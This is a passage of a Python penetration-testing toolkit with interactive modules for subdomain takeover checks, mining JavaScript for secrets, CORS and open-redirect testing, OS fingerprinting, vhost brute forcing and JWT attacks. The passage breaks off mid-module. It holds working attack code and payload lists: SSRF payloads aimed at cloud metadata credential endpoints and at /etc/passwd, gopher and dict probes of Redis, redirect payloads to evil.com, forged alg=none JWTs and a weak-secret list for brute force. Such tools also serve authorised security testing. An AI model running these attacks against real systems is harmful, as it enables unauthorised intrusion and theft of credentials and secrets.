        out(f"  [!] Many 500 errors ({error_5xx}) — possible exploitation attempts!", C.R, indent=4)
    if suspicious_ips:
        out(f"  [!] {len(suspicious_ips)} IPs sent attack payloads!", C.R + C.BOLD, indent=4)

    out(f"\n  LOG FORENSICS SUMMARY:", C.CY + C.BOLD)
    out(f"  Total lines     : {len(lines):,}", C.W, indent=4)
    out(f"  Attack patterns : {total_attacks}", C.R if total_attacks else C.G, indent=4)
    out(f"  Unique IPs      : {len(ip_counter)}", C.W, indent=4)
    out(f"  Suspicious IPs  : {len(suspicious_ips)}", C.R if suspicious_ips else C.G, indent=4)
    Report.score("Log Forensics", max(0, 100 - total_attacks * 5 - len(suspicious_ips) * 10))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 36: SUBDOMAIN TAKEOVER CHECKER (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_subdomain_takeover():
    """Check if subdomains are vulnerable to takeover (dangling DNS)"""
    header("MODULE 36 — SUBDOMAIN TAKEOVER CHECKER")
    domain = input("  Domain (e.g. example.com): ").strip()
    if not domain:
        return

    out(f"Checking subdomain takeover on {domain}...\n", C.Y)

    # Fingerprints for dangling CNAME → service takeover
    takeover_fingerprints = {
        'GitHub':     ['There isn\'t a GitHub Pages site here', 'github.io'],
        'Heroku':     ['No such app', 'herokuapp.com', 'heroku.com'],
        'Shopify':    ['Sorry, this shop is currently unavailable', 'shopify.com'],
        'Fastly':     ['Fastly error: unknown domain', 'fastly.net'],
        'Pantheon':   ['The gods are wise', 'pantheon.io', 'pantheonsite.io'],
        'Tumblr':     ['Whatever you were looking for doesn\'t currently exist', 'tumblr.com'],
        'WordPress':  ['Do you want to register', 'wordpress.com'],
        'Ghost':      ['The thing you were looking for is no longer here', 'ghost.io'],
        'Zendesk':    ['Help Center Closed', 'zendesk.com'],
        'Freshdesk':  ['There is no helpdesk here', 'freshdesk.com'],
        'Bitbucket':  ['Repository not found', 'bitbucket.io'],
        'Azure':      ['404 Web Site not found', 'azurewebsites.net', 'cloudapp.net'],
        'AWS-S3':     ['NoSuchBucket', 'The specified bucket does not exist', 's3.amazonaws.com'],
        'Surge.sh':   ['project not found', 'surge.sh'],
        'Netlify':    ['Not found', 'netlify.app', 'netlify.com'],
        'Vercel':     ['The deployment could not be found', 'vercel.app'],
        'Firebase':   ['No such Firebase app', 'firebaseapp.com'],
        'Cargo':      ['404 Not Found', 'cargo.site'],
        'Helpjuice':  ['We could not find what you\'re looking for', 'helpjuice.com'],
        'Intercom':   ['This page is reserved for artistic dogs', 'custom.intercom.help'],
    }

    vulnerable = []
    checked = 0

    def _check_sub(sub):
        full = f"{sub}.{domain}"
        try:
            ip = socket.gethostbyname(full)
        except socket.gaierror:
            return (full, None, 'NXDOMAIN', None)  # subdomain doesn't exist
        # Try HTTP
        for scheme in ('https', 'http'):
            try:
                r = requests.get(f"{scheme}://{full}", timeout=5,
                                 headers={'User-Agent':'Mozilla/5.0'},
                                 allow_redirects=True)
                body = r.text
                for svc, fingerprints in takeover_fingerprints.items():
                    for fp in fingerprints:
                        if fp.lower() in body.lower():
                            return (full, ip, 'VULNERABLE', svc)
                return (full, ip, 'OK', None)
            except:
                continue
        return (full, ip, 'UNKNOWN', None)

    # Check top subdomains most likely to have dangling CNAME
    check_subs = ['www','blog','shop','app','mail','dev','staging','beta','demo',
                  'api','static','cdn','media','assets','test','docs','support',
                  'help','forum','wiki','news','careers','jobs','billing','portal',
                  'admin','dashboard','status','git','jenkins','ci','grafana']

    out(f"  Checking {len(check_subs)} subdomains for dangling CNAME...", C.CY)
    with ThreadPoolExecutor(max_workers=20) as pool:
        futs = [pool.submit(_check_sub, s) for s in check_subs]
        for f in as_completed(futs):
            full, ip, status, svc = f.result()
            checked += 1
            if status == 'VULNERABLE':
                vulnerable.append((full, ip, svc))
                out(f"  [!!!] VULNERABLE: {full} → {svc} takeover possible!", C.R + C.BOLD, indent=4)
                Report.add("Subdomain Takeover", full, f"{svc} takeover", "critical")
            elif status == 'OK':
                out(f"  [ + ] {full:<40} {ip}", C.G, indent=4)
            elif status == 'NXDOMAIN':
                pass  # skip non-existent

    out(f"\n  TAKEOVER RESULTS:", C.CY + C.BOLD)
    out(f"  Checked   : {checked}", C.W, indent=4)
    out(f"  Vulnerable: {len(vulnerable)}", C.R + C.BOLD if vulnerable else C.G, indent=4)
    if vulnerable:
        out(f"\n  [!] CRITICAL FINDINGS:", C.R + C.BOLD)
        for full, ip, svc in vulnerable:
            out(f"    → {full} ({ip}) → {svc} takeover!", C.R, indent=6)
        out(f"\n  Remediation: Remove dangling CNAME records from DNS immediately!", C.Y)
    else:
        out(f"  [+] No subdomain takeover vulnerabilities detected", C.G)
    Report.score("Subdomain Takeover", max(0, 100 - len(vulnerable) * 30))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 37: JAVASCRIPT RECON (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_js_recon():
    """Extract secrets, endpoints, and vulnerabilities from JavaScript files"""
    header("MODULE 37 — JAVASCRIPT RECON")
    url = input("  Target URL (e.g. https://example.com): ").strip()
    if not url.startswith('http'): url = 'https://' + url
    url = url.rstrip('/')

    out(f"Mining JavaScript files from {url}...\n", C.Y)

    # Secret patterns in JS
    secret_patterns = {
        'API Key':         r'(?i)(api[_-]?key|apikey)\s*[=:\s]+[\'"](\w{16,})[\'"]',
        'AWS Key':         r'AKIA[0-9A-Z]{16}',
        'AWS Secret':      r'(?i)(aws[_-]?secret|aws_secret_access_key)\s*[=:\s]+[\'"](\S{20,})[\'"]',
        'Private Key':     r'-----BEGIN (RSA |EC |DSA )?PRIVATE KEY',
        'JWT Token':       r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{5,}\.[A-Za-z0-9_-]{5,}',
        'Password':        r'(?i)(password|passwd|pass)\s*[=:\s]+[\'"](\S{6,})[\'"]',
        'Secret':          r'(?i)(secret[_-]?key|client_secret)\s*[=:\s]+[\'"](\S{8,})[\'"]',
        'Bearer Token':    r'Bearer\s+[A-Za-z0-9_\-\.]{20,}',
        'Firebase URL':    r'https://[a-z0-9-]+\.firebaseio\.com',
        'Google API':      r'AIza[0-9A-Za-z\-_]{35}',
        'Slack Token':     r'xox[baprs]-[0-9a-zA-Z]{10,}',
        'Stripe Key':      r'sk_live_[0-9a-zA-Z]{24,}',
        'GitHub Token':    r'ghp_[0-9a-zA-Z]{36}',
        'Twilio':          r'SK[0-9a-fA-F]{32}',
        'SSH Key':         r'-----BEGIN OPENSSH PRIVATE KEY',
    }

    # Endpoint patterns
    endpoint_patterns = [
        r'[\'"](/api/[^\'"|\s]+)',
        r'[\'"](https?://[^\'"|\s]+)',
        r'fetch\([\'"](/[^\'"|\s]+)',
        r'axios\.(get|post|put|delete)\([\'"](/[^\'"|\s]+)',
        r'url:\s*[\'"](/[^\'"|\s]+)',
    ]

    all_secrets = []
    all_endpoints = set()
    js_files_found = []

    # Step 1: Discover JS files from main page
    try:
        out(f"  Step 1: Crawling main page for JS files...", C.CY + C.BOLD)
        r = requests.get(url, timeout=10, headers={'User-Agent':'Mozilla/5.0'})
        js_urls = re.findall(r'src=[\'"]([^\'"]+\.js[^\'"]*)[\'"]', r.text)
        # Make absolute
        for js in js_urls:
            if js.startswith('http'):
                js_files_found.append(js)
            elif js.startswith('/'):
                parsed = urlparse(url)
                js_files_found.append(f"{parsed.scheme}://{parsed.netloc}{js}")
            else:
                js_files_found.append(f"{url}/{js}")
        out(f"  Found {len(js_files_found)} JS files", C.W, indent=4)
    except Exception as e:
        out(f"  [!] Error crawling page: {e}", C.R)

    # Also check common JS paths
    common_js = ['/static/js/main.js','/assets/js/app.js','/js/app.js',
                 '/bundle.js','/main.js','/app.js','/dist/app.js',
                 '/static/js/bundle.js','/build/static/js/main.chunk.js']
    for path in common_js:
        full = f"{url}{path}"
        if full not in js_files_found:
            js_files_found.append(full)

    # Step 2: Analyze each JS file
    out(f"\n  Step 2: Analyzing {len(js_files_found)} JS files for secrets...", C.CY + C.BOLD)
    for js_url in js_files_found[:20]:  # Limit to 20
        try:
            r = requests.get(js_url, timeout=8,
                             headers={'User-Agent':'Mozilla/5.0'})
            if r.status_code != 200 or 'javascript' not in r.headers.get('content-type',''):
                continue
            content = r.text
            short = js_url.split('/')[-1][:40]

            file_findings = []

            # Check secrets
            for name, pattern in secret_patterns.items():
                matches = re.findall(pattern, content)
                if matches:
                    for m in matches[:3]:
                        val = m if isinstance(m, str) else m[-1]
                        file_findings.append((name, val[:60]))
                        all_secrets.append((name, val[:60], short))
                        Report.add("JS Recon", f"secret_{name}",
                                   f"{name} in {short}", "critical")

            # Extract endpoints
            for pattern in endpoint_patterns:
                for m in re.findall(pattern, content):
                    ep = m if isinstance(m, str) else m[-1]
                    if len(ep) > 5:
                        all_endpoints.add(ep)

            if file_findings:
                out(f"  [!!!] {short}: {len(file_findings)} secrets found!", C.R + C.BOLD, indent=4)
                for name, val in file_findings:
                    out(f"    [{name}] {val}", C.R, indent=6)
            else:
                out(f"  [ + ] {short}: clean", C.DIM, indent=4)

        except:
            pass

    # Results
    out(f"\n  JS RECON RESULTS:", C.CY + C.BOLD)
    out(f"  JS files analyzed : {min(len(js_files_found), 20)}", C.W, indent=4)
    out(f"  Secrets found     : {len(all_secrets)}", C.R + C.BOLD if all_secrets else C.G, indent=4)
    out(f"  Endpoints found   : {len(all_endpoints)}", C.W, indent=4)

    if all_endpoints:
        out(f"\n  DISCOVERED ENDPOINTS (top 20):", C.CY + C.BOLD)
        for ep in list(all_endpoints)[:20]:
            out(f"    {ep}", C.W, indent=4)

    Report.score("JS Recon", max(0, 100 - len(all_secrets) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 38: CORS MISCONFIGURATION TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_cors_tester():
    """Test for CORS misconfigurations — reflected origin, null origin, wildcard"""
    header("MODULE 38 — CORS MISCONFIGURATION TESTER")
    url = input("  Target URL: ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing CORS policy on {url}...\n", C.Y)

    # Test origins
    test_origins = [
        "https://evil.com",
        "null",
        "https://attacker.com",
        f"https://{urlparse(url).netloc}.evil.com",   # suffix bypass
        f"https://evil.{urlparse(url).netloc}",        # prefix bypass
        "http://localhost",
        "http://127.0.0.1",
        "https://accounts.google.com",
    ]

    vulns = []

    for origin in test_origins:
        try:
            r = requests.get(url, timeout=7,
                             headers={
                                 'Origin': origin,
                                 'User-Agent': 'Mozilla/5.0',
                             })
            acao = r.headers.get('Access-Control-Allow-Origin', '')
            acac = r.headers.get('Access-Control-Allow-Credentials', '')

            if acao == '*':
                out(f"  [!] Wildcard CORS: Origin=* (allows all origins)", C.Y, indent=4)
                vulns.append(('Wildcard CORS', origin, 'MEDIUM'))
            elif acao == origin:
                is_creds = 'true' in acac.lower()
                severity = 'CRITICAL' if is_creds else 'HIGH'
                color = C.R + C.BOLD if is_creds else C.R
                out(f"  [!!!] Reflected Origin: {origin}", color, indent=4)
                out(f"        Allow-Credentials: {acac or 'not set'}", color, indent=4)
                if is_creds:
                    out(f"        → Credentials exposed to {origin}!", C.R + C.BOLD, indent=4)
                vulns.append((f'Reflected CORS + Creds={is_creds}', origin, severity))
                Report.add("CORS Test", f"reflected_{origin[:30]}",
                           f"ACAO={acao}, ACAC={acac}", severity.lower())
            else:
                out(f"  [ + ] {origin[:40]}: not reflected (ACAO={acao[:30] or 'none'})", C.G, indent=4)

        except Exception as e:
            out(f"  [x] {origin[:40]}: {e}", C.DIM, indent=4)

    # Also test preflight
    out(f"\n  Preflight OPTIONS test...", C.CY + C.BOLD)
    try:
        r = requests.options(url, timeout=7, headers={
            'Origin': 'https://evil.com',
            'Access-Control-Request-Method': 'POST',
            'Access-Control-Request-Headers': 'Content-Type, Authorization',
        })
        acrm = r.headers.get('Access-Control-Allow-Methods', '')
        acrh = r.headers.get('Access-Control-Allow-Headers', '')
        out(f"  Allowed Methods : {acrm or 'not set'}", C.W, indent=4)
        out(f"  Allowed Headers : {acrh or 'not set'}", C.W, indent=4)
        if 'DELETE' in acrm or 'PUT' in acrm:
            out(f"  [!] Dangerous methods allowed in CORS preflight!", C.R, indent=4)
            vulns.append(('Dangerous methods in preflight', acrm, 'HIGH'))
    except:
        pass

    out(f"\n  CORS TEST SUMMARY:", C.CY + C.BOLD)
    out(f"  Origins tested  : {len(test_origins)}", C.W, indent=4)
    out(f"  Vulnerabilities : {len(vulns)}", C.R + C.BOLD if vulns else C.G, indent=4)
    if vulns:
        for vname, origin, sev in vulns:
            out(f"    [{sev}] {vname} — Origin: {origin[:50]}", C.R, indent=4)
    else:
        out(f"  [+] CORS policy appears correctly configured", C.G, indent=4)
    Report.score("CORS Test", max(0, 100 - len(vulns) * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 39: TCP FINGERPRINTING (Recon)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_tcp_fingerprint():
    """OS fingerprinting via TTL, TCP window size, banner analysis"""
    header("MODULE 39 — TCP / OS FINGERPRINTING")
    target = input("  Target IP/Domain: ").strip()
    if not target:
        return
    try:
        ip = socket.gethostbyname(target)
    except:
        ip = target

    out(f"Fingerprinting {target} ({ip})...\n", C.Y)

    # TTL-based OS guess via ICMP (Windows ping)
    out(f"  [1] TTL-Based OS Detection:", C.CY + C.BOLD)
    try:
        ping = subprocess.run(['ping', '-n', '3', ip], capture_output=True,
                              text=True, timeout=10)
        ttl_match = re.search(r'TTL=?(\d+)', ping.stdout, re.I)
        if ttl_match:
            ttl = int(ttl_match.group(1))
            out(f"  TTL value: {ttl}", C.W, indent=4)
            if ttl <= 64:
                os_guess = "Linux / Unix / Android / macOS"
            elif ttl <= 128:
                os_guess = "Windows (XP/Vista/7/8/10/11)"
            elif ttl <= 255:
                os_guess = "Cisco / Solaris / network device"
            else:
                os_guess = "Unknown"
            out(f"  OS Guess: {os_guess}", C.G + C.BOLD, indent=4)
            Report.add("TCP Fingerprint", "ttl_os_guess", f"TTL={ttl} → {os_guess}")
    except Exception as e:
        out(f"  [!] Ping failed: {e}", C.R)

    # Banner grabbing — service identification
    out(f"\n  [2] Service Banner Analysis:", C.CY + C.BOLD)
    banner_ports = [
        (21, 'FTP'), (22, 'SSH'), (23, 'Telnet'), (25, 'SMTP'),
        (80, 'HTTP'), (110, 'POP3'), (143, 'IMAP'), (443, 'HTTPS'),
        (3306, 'MySQL'), (5432, 'PostgreSQL'), (6379, 'Redis'),
        (8080, 'HTTP-Alt'), (27017, 'MongoDB'),
    ]

    def _grab_banner(port, svc):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            if s.connect_ex((ip, port)) != 0:
                s.close()
                return None
            if port in (80, 8080):
                s.send(b"HEAD / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n\r\n")
            elif port == 443:
                s.close()
                try:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    s2 = ctx.wrap_socket(socket.socket(), server_hostname=target)
                    s2.settimeout(3)
                    s2.connect((ip, 443))
                    s2.send(b"HEAD / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n\r\n")
                    banner = s2.recv(512).decode(errors='ignore')
                    s2.close()
                    return (port, svc, banner[:200])
                except:
                    return None
            bnr = s.recv(512).decode(errors='ignore').strip()[:200]
            s.close()
            if bnr:
                return (port, svc, bnr)
        except:
            pass
        return None

    os_hints = []
    for port, svc in banner_ports:
        r = _grab_banner(port, svc)
        if r:
            prt, srv, bnr = r
            out(f"  [{prt:5}] {srv:<15} {bnr[:70]}", C.G, indent=4)
            Report.add("TCP Fingerprint", f"banner_{prt}", bnr[:100])

            # OS hints from banner
            bnrl = bnr.lower()
            if 'ubuntu' in bnrl or 'debian' in bnrl:
                os_hints.append('Linux (Ubuntu/Debian)')
            elif 'centos' in bnrl or 'rhel' in bnrl or 'fedora' in bnrl:
                os_hints.append('Linux (RHEL/CentOS)')
            elif 'windows' in bnrl or 'microsoft' in bnrl or 'iis' in bnrl:
                os_hints.append('Windows (IIS/Microsoft)')
            elif 'freebsd' in bnrl or 'openbsd' in bnrl:
                os_hints.append('BSD')
            elif 'openssh' in bnrl:
                ver_m = re.search(r'openssh_(\S+)', bnrl)
                if ver_m:
                    ver = ver_m.group(1)
                    out(f"  [SSH] Version: {ver} — check CVE database for exploits", C.Y, indent=4)

    if os_hints:
        out(f"\n  [3] OS Confirmation from Banners:", C.CY + C.BOLD)
        for hint in set(os_hints):
            out(f"  → {hint}", C.G, indent=4)
        Report.add("TCP Fingerprint", "os_confirmed", ', '.join(set(os_hints)))

    # HTTP fingerprinting
    out(f"\n  [4] HTTP Server Fingerprint:", C.CY + C.BOLD)
    for scheme in ('http', 'https'):
        try:
            r = requests.get(f"{scheme}://{target}", timeout=6,
                             headers={'User-Agent':'Mozilla/5.0'})
            server = r.headers.get('Server', 'not disclosed')
            powered = r.headers.get('X-Powered-By', 'not disclosed')
            aspnet = r.headers.get('X-AspNet-Version', '')
            out(f"  Server      : {server}", C.W, indent=4)
            out(f"  Powered-By  : {powered}", C.W, indent=4)
            if aspnet:
                out(f"  ASP.NET     : {aspnet}", C.Y, indent=4)
            if server != 'not disclosed':
                Report.add("TCP Fingerprint", "http_server", server)
            break
        except:
            continue

    Report.score("TCP Fingerprint", 60)

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 40: OPEN REDIRECT & SSRF TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_redirect_ssrf():
    """Test for Open Redirect and SSRF vulnerabilities in URL parameters"""
    header("MODULE 40 — OPEN REDIRECT & SSRF TESTER")
    url = input("  Target URL: ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing {url} for Open Redirect and SSRF...\n", C.Y)

    # Open Redirect payloads
    redirect_payloads = [
        'https://evil.com', 'http://evil.com',
        '//evil.com', '///evil.com',
        '/\\evil.com', '\\/evil.com',
        'https://evil.com%2F@legit.com',
        'https://legit.com.evil.com',
        'https://evil.com?legit.com',
        'javascript:alert(1)',
        '\t//evil.com', '%09//evil.com',
        '%0a//evil.com', '%0d%0a//evil.com',
        'https:%2F%2Fevil.com',
        'HtTpS://evil.com',
    ]

    # SSRF payloads
    ssrf_payloads = [
        'http://127.0.0.1',
        'http://localhost',
        'http://169.254.169.254',            # AWS metadata
        'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
        'http://metadata.google.internal',    # GCP metadata
        'http://100.100.100.200',             # Alibaba Cloud metadata
        'http://192.168.1.1',
        'http://10.0.0.1',
        'http://0.0.0.0',
        'file:///etc/passwd',
        'file:///c:/windows/win.ini',
        'dict://localhost:6379/info',         # Redis SSRF
        'gopher://localhost:6379/_PING',      # Gopher SSRF
        'ftp://127.0.0.1/etc/passwd',
    ]

    # Common redirect parameters
    redirect_params = [
        'redirect', 'url', 'next', 'return', 'returnUrl', 'returnTo',
        'redirect_uri', 'callback', 'goto', 'target', 'dest', 'destination',
        'redir', 'redirect_url', 'login_url', 'logout_url', 'continue',
        'forward', 'location', 'go', 'path', 'out', 'view',
    ]

    redirect_vulns = []
    ssrf_vulns = []

    # Test Open Redirect
    out(f"  Phase 1: Open Redirect Testing ({len(redirect_params)} parameters × {len(redirect_payloads)} payloads)", C.CY + C.BOLD)
    for param in redirect_params:
        for payload in redirect_payloads[:5]:  # Top 5 per param
            try:
                test_url = f"{url}?{param}={requests.utils.quote(payload)}"
                r = requests.get(test_url, timeout=5, allow_redirects=False,
                                 headers={'User-Agent':'Mozilla/5.0'})
                loc = r.headers.get('Location', '')
                if loc and 'evil.com' in loc:
                    redirect_vulns.append((param, payload, loc))
                    out(f"  [!!!] OPEN REDIRECT: ?{param}={payload[:30]}", C.R + C.BOLD, indent=4)
                    out(f"        Location: {loc[:60]}", C.R, indent=4)
                    Report.add("Redirect/SSRF", f"open_redirect_{param}",
                               f"?{param}= → {loc[:50]}", "high")
                    break
            except:
                pass

    # Test SSRF
    out(f"\n  Phase 2: SSRF Testing ({len(redirect_params)} params × {len(ssrf_payloads)} payloads)", C.CY + C.BOLD)
    ssrf_indicators = [
        'ami-id', 'instance-id', 'security-credentials',  # AWS
        'root:x:0:0',                                       # /etc/passwd
        'for 16-bit app support',                           # win.ini
        '+PONG', 'redis_version',                           # Redis
        'root@',
    ]
    for param in redirect_params[:8]:  # Top 8 params
        for payload in ssrf_payloads[:5]:
            try:
                test_url = f"{url}?{param}={requests.utils.quote(payload)}"
                r = requests.get(test_url, timeout=6, allow_redirects=True,
                                 headers={'User-Agent':'Mozilla/5.0'})
                body = r.text
                for ind in ssrf_indicators:
                    if ind.lower() in body.lower():
                        ssrf_vulns.append((param, payload, ind))
                        out(f"  [!!!] SSRF: ?{param}={payload[:40]}", C.R + C.BOLD, indent=4)
                        out(f"        Response contains: '{ind}'", C.R, indent=4)
                        Report.add("Redirect/SSRF", f"ssrf_{param}",
                                   f"?{param}={payload[:40]} → '{ind}'", "critical")
                        break
            except:
                pass

    out(f"\n  REDIRECT/SSRF RESULTS:", C.CY + C.BOLD)
    out(f"  Open Redirect: {len(redirect_vulns)}", C.R + C.BOLD if redirect_vulns else C.G, indent=4)
    out(f"  SSRF          : {len(ssrf_vulns)}", C.R + C.BOLD if ssrf_vulns else C.G, indent=4)
    total = len(redirect_vulns) + len(ssrf_vulns)
    if not total:
        out(f"  [+] No redirect/SSRF vulnerabilities found", C.G)
    Report.score("Redirect/SSRF", max(0, 100 - total * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 41: VHOST BRUTE FORCE (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_vhost_brute():
    """Discover hidden virtual hosts on a web server via Host header manipulation"""
    header("MODULE 41 — VHOST BRUTE FORCE")
    url = input("  Target URL (e.g. https://10.0.0.5): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Brute-forcing virtual hosts on {url}...\n", C.Y)

    # Common vhost wordlist — these are subdomains that might exist as VHosts
    vhosts = [
        'localhost', 'admin', 'api', 'dev', 'staging', 'test', 'internal',
        'mail', 'smtp', 'pop', 'imap', 'webmail', 'intranet', 'extranet',
        'portal', 'dashboard', 'panel', 'cpanel', 'whm', 'plesk',
        'backup', 'db', 'mysql', 'postgres', 'redis', 'mongo', 'elastic',
        'jenkins', 'git', 'gitlab', 'bitbucket', 'sonar', 'nexus',
        'grafana', 'kibana', 'prometheus', 'consul', 'vault', 'nomad',
        'docker', 'registry', 'k8s', 'kubernetes', 'rancher',
        'monitoring', 'nagios', 'zabbix', 'icinga', 'cacti',
        'wiki', 'docs', 'help', 'support', 'ticket', 'jira',
        'crm', 'erp', 'cms', 'lms', 'shop', 'store', 'market',
        'blog', 'news', 'forum', 'community', 'social',
        'video', 'stream', 'cdn', 'static', 'assets', 'media',
        'vpn', 'proxy', 'gateway', 'auth', 'sso', 'login', 'oauth',
        'secret', 'private', 'hidden', 'debug', 'dev-api', 'beta',
        'alpha', 'sandbox', 'uat', 'preprod', 'demo', 'qa',
        'old', 'legacy', 'v1', 'v2', 'v3', 'mobile', 'app',
        'billing', 'invoice', 'pay', 'checkout', 'order', 'cart',
        'hr', 'finance', 'legal', 'it', 'ops', 'devops', 'infra',
        'staging-api', 'prod', 'production', 'live', 'release',
        'web1', 'web2', 'web3', 'app1', 'app2', 'api1', 'api2',
        'mail1', 'mail2', 'ns1', 'ns2', 'mx1', 'mx2',
        'server1', 'server2', 'node1', 'node2', 'worker1', 'worker2',
        'cache1', 'cache2', 'db1', 'db2', 'lb1', 'lb2',
        'test1', 'test2', 'dev1', 'dev2', 'staging1', 'staging2',
        'internal-api', 'internal-admin', 'internal-docs',
        'management', 'mgmt', 'manage', 'admin-panel',
        'phpmyadmin', 'adminer', 'mysql-admin', 'pgadmin',
        'rabbitmq', 'activemq', 'kafka', 'zookeeper',
        'etcd', 'haproxy', 'nginx', 'apache', 'httpd',
    ]

    found = []
    t0 = time.time()

    # Get baseline response
    try:
        base_resp = requests.get(url, timeout=7,
                                  headers={'User-Agent':'Mozilla/5.0'})
        base_size = len(base_resp.content)
        base_code = base_resp.status_code
        out(f"  Baseline: {base_code} / {base_size} bytes", C.W, indent=4)
    except:
        base_size = 0
        base_code = 0

    out(f"  Testing {len(vhosts)} virtual hosts...\n", C.Y)

    def _check_vhost(vhost):
        try:
            r = requests.get(url, timeout=5,
                             headers={
                                 'Host': vhost,
                                 'User-Agent': 'Mozilla/5.0',
                             }, allow_redirects=False)
            return (vhost, r.status_code, len(r.content), r.headers.get('Server',''))
        except:
            return (vhost, 0, 0, '')

    with ThreadPoolExecutor(max_workers=30) as pool:
        futs = [pool.submit(_check_vhost, vh) for vh in vhosts]
        for f in as_completed(futs):
            vh, code, size, server = f.result()
            if code == 0:
                continue
            # Different response = possible vhost found!
            if code != base_code or abs(size - base_size) > 50:
                found.append((vh, code, size, server))
                color = C.G if code == 200 else C.Y
                out(f"  [!] {vh:<30} {code} / {size}B", color, indent=4)
                Report.add("VHost Bruteforce", vh,
                           f"{code} / {size}B", "high" if code == 200 else "medium")

    elapsed = time.time() - t0
    out(f"\n  VHOST BRUTE RESULTS ({elapsed:.1f}s):", C.CY + C.BOLD)
    out(f"  Tested  : {len(vhosts)}", C.W, indent=4)
    out(f"  Found   : {len(found)}", C.R + C.BOLD if found else C.G, indent=4)
    if found:
        out(f"\n  DISCOVERED VHOSTS:", C.R + C.BOLD)
        for vh, code, size, srv in found:
            out(f"    → {vh:<30} HTTP {code} ({size}B) Server: {srv or 'unknown'}", C.R, indent=4)
        out(f"\n  Remediation: Configure web server to reject unknown Host headers!", C.Y)
    Report.score("VHost Bruteforce", max(0, 100 - len(found) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 42: JWT VULNERABILITY TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_jwt_vuln():
    """Test JWT tokens for known vulnerabilities — none algorithm, weak secrets, expiry"""
    header("MODULE 42 — JWT VULNERABILITY TESTER")
    token = input("  Paste JWT token: ").strip()
    if not token:
        out("  [!] No token provided", C.R)
        return

    out(f"Analyzing JWT token...\n", C.Y)
    vulns = []

    # Split JWT
    parts = token.split('.')
    if len(parts) != 3:
        out(f"  [!] Invalid JWT format (expected 3 parts, got {len(parts)})", C.R)
        return

    header_b64, payload_b64, signature_b64 = parts

    # Decode header
    try:
        header_json = base64.urlsafe_b64decode(header_b64 + '==').decode()
        header_data = json.loads(header_json)
        out(f"  HEADER:", C.CY + C.BOLD)
        out(f"    Algorithm : {header_data.get('alg', 'N/A')}", C.W, indent=4)
        out(f"    Type      : {header_data.get('typ', 'N/A')}", C.W, indent=4)
        out(f"    Key ID    : {header_data.get('kid', 'N/A')}", C.W, indent=4)
        out(f"    Raw       : {header_json}", C.DIM, indent=4)
    except Exception as e:
        out(f"  [!] Cannot decode header: {e}", C.R)
        return

    # Decode payload
    try:
        payload_json = base64.urlsafe_b64decode(payload_b64 + '==').decode()
        payload_data = json.loads(payload_json)
        out(f"\n  PAYLOAD:", C.CY + C.BOLD)
        for k, v in payload_data.items():
            out(f"    {k:<20}: {v}", C.W, indent=4)
    except Exception as e:
        out(f"  [!] Cannot decode payload: {e}", C.R)
        return

    alg = header_data.get('alg', '').upper()

    # Test 1: None algorithm
    out(f"\n  VULNERABILITY TESTS:", C.CY + C.BOLD)
    out(f"  [1] None Algorithm Bypass:", C.Y)
    none_header = base64.urlsafe_b64encode(
        json.dumps({'alg':'none','typ':'JWT'}).encode()
    ).rstrip(b'=').decode()
    none_token = f"{none_header}.{payload_b64}."
    out(f"    Forged token (alg=none): {none_token[:60]}...", C.R, indent=4)
    out(f"    → If server accepts this, alg=none bypass is possible!", C.R + C.BOLD, indent=4)
    vulns.append(('None Algorithm', 'HIGH'))
    Report.add("JWT Vuln", "none_alg", "Forged none-alg token", "critical")

    # Test 2: Weak secret brute force (HS256 only)
    if alg in ('HS256', 'HS384', 'HS512'):
        out(f"  [2] Weak Secret Detection (brute-force):", C.Y)
        weak_secrets = [
            'secret', 'password', 'key', '123456', 'admin', 'jwt',
            'token', 'auth', 'mysecret', 'supersecret', 'changeme',
            'default', 'test', 'hello', 'qwerty', 'letmein',
            'welcome', 'monkey', 'dragon', 'master', 'abc123',
            'iloveyou', 'trustno1', 'sunshine', 'princess',
            'your_jwt_secret', 'jwt_secret', 'app_secret',
            'my_secret_key', 'super_secret', 'secret_key',
            'HS256_secret', 'HS512_secret', 'signing_key',
        ]
        import hmac
        craked = False
